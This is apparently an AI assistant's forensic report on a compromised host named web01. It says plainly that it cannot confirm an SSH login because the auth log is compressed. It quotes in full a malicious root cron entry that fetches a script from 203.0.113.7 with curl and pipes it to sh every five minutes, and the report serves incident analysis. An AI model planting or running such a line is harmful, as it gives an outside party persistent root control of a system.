**I cannot determine from the available evidence whether an SSH login succeeded.**

The only auth log on the filesystem is `${EVIDENCE}/fs/var/log/auth.log.2.gz` — a gzip-compressed file (465 bytes uncompressed). The findevil auth-analysis tools require plaintext input and cannot decompress it, so I'm unable to parse SSH login events.

**What I did find:** The host (hostname `web01`) is compromised. A malicious cron job exists at `case01/fs/etc/cron.d/sysupdate`:

```
*/5 * * * * root curl -fsSL http://203.0.113.7/u.sh | sh
```

This downloads and executes a remote script from `203.0.113.7` as root every 5 minutes — a textbook persistence mechanism. This confirms post-compromise activity, but the initial access vector (SSH brute-force success or otherwise) cannot be confirmed or denied without the decompressed auth log.

**Next step:** If you can decompress `auth.log.2.gz` and place the plaintext file in the evidence directory, I can immediately analyze it for brute-force attempts and successful SSH logins.
